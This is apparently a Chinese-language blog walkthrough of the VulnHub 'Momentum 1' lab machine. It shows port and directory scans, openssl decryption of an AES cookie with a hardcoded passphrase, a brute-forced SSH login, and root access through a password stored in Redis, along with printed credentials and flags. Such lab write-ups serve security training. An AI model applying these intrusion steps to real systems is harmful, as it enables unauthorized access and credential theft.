---
date: 2025-11-23T15:18:32+08:00
title : 'VulnHub-Momentum 1'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
$ nmap -sn 192.168.31.0/24 | grep PCS -B 2
Nmap scan report for Momentum (192.168.31.18)
Host is up (0.00014s latency).
MAC Address: 08:00:27:B1:29:4E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ nmap -p- 192.168.31.18 --min-rate 5000 -oN nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-23 02:24 EST
Nmap scan report for Momentum (192.168.31.18)
Host is up (0.00038s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:B1:29:4E (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.46 seconds


$ feroxbuster -u 'http://192.168.31.18/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt -C 404,502 -q
                                                                                                                                                                                             404      GET        9l       31w      275c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter                                                      403      GET        9l       28w      278c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter                                                      Scanning: http://192.168.31.18/
200      GET       83l      472w    39186c http://192.168.31.18/img/d.jpg
200      GET      829l     3510w   385753c http://192.168.31.18/img/c.jpg
200      GET     1277l     6588w   574848c http://192.168.31.18/img/b.jpg
200      GET     2127l    15854w   885927c http://192.168.31.18/img/a.jpg
200      GET       58l      154w     2001c http://192.168.31.18/index.html
301      GET        9l       28w      312c http://192.168.31.18/img => http://192.168.31.18/img/
301      GET        9l       28w      312c http://192.168.31.18/css => http://192.168.31.18/css/
301      GET        9l       28w      315c http://192.168.31.18/manual => http://192.168.31.18/manual/
301      GET        9l       28w      311c http://192.168.31.18/js => http://192.168.31.18/js/
200      GET       10l       19w      267c http://192.168.31.18/js/main.js
200      GET      113l      203w     1870c http://192.168.31.18/css/style.css
200      GET       58l      154w     2001c http://192.168.31.18/
301      GET        9l       28w      318c http://192.168.31.18/manual/de => http://192.168.31.18/manual/de/
...
```

之后全是一些 manual 的资源

我们需要实时观察请求和相应，对于靶机来说还要看它的 cookie 的特征和可能的编码等

![截图 1](assets/001.png)

```text
U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt
```

![截图 2](assets/002.png)

![截图 3](assets/003.png)

```text
$ echo 'U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt' | openssl enc -d -aes-256-cbc -base64 -md md5 -pass pass:"SecretPassphraseMomentum"
*** WARNING : deprecated key derivation used.
Using -iter or -pbkdf2 would be better.
auxerre-alienum##
```

https://stackblitz.com/edit/cryptojs-aes-encrypt-decrypt?file=index.js 我们也可以使用这个网站进行在线破解

![截图 4](assets/004.png)

或者我们也能够使用本地的托管服务进行加载这个js，然后进行破解

```text
$ goshs -i 192.168.31.187 -p 80
INFO   [2025-11-24 00:19:27] You are running the newest version (v1.1.2) of goshs
INFO   [2025-11-24 00:19:27] mDNS service registered as http://kali.local:80
INFO   [2025-11-24 00:19:27] Download embedded file at: /example.txt?embedded
INFO   [2025-11-24 00:19:27] Serving on 192.168.31.187:80
INFO   [2025-11-24 00:19:27] Serving HTTP from /home/dingtom
```

下面详细过程略，就是引用 js 之后再按照 main.js 解密使用就行

能直接一次解出的原因是

```text
https://security.snyk.io/package/npm/crypto-js/3.1.2
```

就是默认只使用了一次加密，所以默认解密能够直接解出

```text
$ curl -i https://gist.githubusercontent.com/jarheadjred/349f4901ebcceb3cd1ca/raw/c8151657cc667ce566ed39db86fc48e3d3fa3c91/CryptoJS.v.3.1.2 -I
HTTP/2 200
cache-control: max-age=300
content-security-policy: default-src 'none'; style-src 'unsafe-inline'; sandbox
content-type: text/plain; charset=utf-8
etag: "1e708580c9d60c3d20441d140c0cdda8d9b216a6f610469169fdb2524c98cb0e"
strict-transport-security: max-age=31536000
x-content-type-options: nosniff
x-frame-options: deny
x-xss-protection: 1; mode=block
x-github-request-id: 3B30:0A18:48BAFE:8EF9FF:6923EBE2
accept-ranges: bytes
date: Mon, 24 Nov 2025 05:24:13 GMT
via: 1.1 varnish
x-served-by: cache-sin-wsss1830028-SIN
x-cache: HIT
x-cache-hits: 1
x-timer: S1763961853.139682,VS0,VE5
vary: Authorization,Accept-Encoding
access-control-allow-origin: *
cross-origin-resource-policy: cross-origin
x-fastly-request-id: 5b098ea9c22b910139c596b64f25e8d1eaa2854d
expires: Mon, 24 Nov 2025 05:29:13 GMT
source-age: 20
content-length: 8950

content-security-policy: default-src 'none'; style-src 'unsafe-inline'; sandbox
content-type: text/plain; charset=utf-8
x-content-type-options: nosniff
```

这三点导致你无法直接从 github 的 raw 去引用 js

default-src 'none' - 默认禁止所有资源加载（脚本、图片、字体等）

```text
style-src 'unsafe-inline' - 只允许内联样式（<style>标签或style属性）
```

sandbox - 启用沙箱模式，限制页面权限

Content-Type - 声明内容类型为纯文本，UTF-8编码

X-Content-Type-Options: nosniff - 阻止浏览器MIME类型嗅探，强制使用声明的Content-Type

可经过爆破测试测出 auxerre:auxerre-alienum## 这对 SSH 凭据

```text
(remote) auxerre@Momentum:/home/auxerre$ id
uid=1000(auxerre) gid=1000(auxerre) groups=1000(auxerre),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev),111(bluetooth)
(remote) auxerre@Momentum:/home/auxerre$ cat user.txt
[ Momentum - User Owned ]
---------------------------------------
flag : 84157165c30ad34d18945b647ec7f647
---------------------------------------

(remote) auxerre@Momentum:/home/auxerre$ ss -tunlp
Netid      State       Recv-Q      Send-Q           Local Address:Port           Peer Address:Port
udp        UNCONN      0           0                      0.0.0.0:68                  0.0.0.0:*
tcp        LISTEN      0           128                  127.0.0.1:6379                0.0.0.0:*
tcp        LISTEN      0           128                    0.0.0.0:22                  0.0.0.0:*
tcp        LISTEN      0           128                      [::1]:6379                   [::]:*
tcp        LISTEN      0           128                          *:80                        *:*
tcp        LISTEN      0           128                       [::]:22                     [::]:*
```

有 6379

```text
(remote) auxerre@Momentum:/home/auxerre$ ps -ef
...
redis      450     1  0 08:34 ?        00:00:01 /usr/bin/redis-server 127.0.0.1:6379
...
```

是 redis

```text
(remote) auxerre@Momentum:/home/auxerre$ redis-cli
127.0.0.1:6379> keys *
1) "rootpass"
127.0.0.1:6379> get rootpass
"m0mentum-al1enum##"

(remote) root@Momentum:/root# id
uid=0(root) gid=0(root) groups=0(root)
(remote) root@Momentum:/root# cat root.txt
[ Momentum - Rooted ]
---------------------------------------
Flag : 658ff660fdac0b079ea78238e5996e40
---------------------------------------
by alienum with <3
```
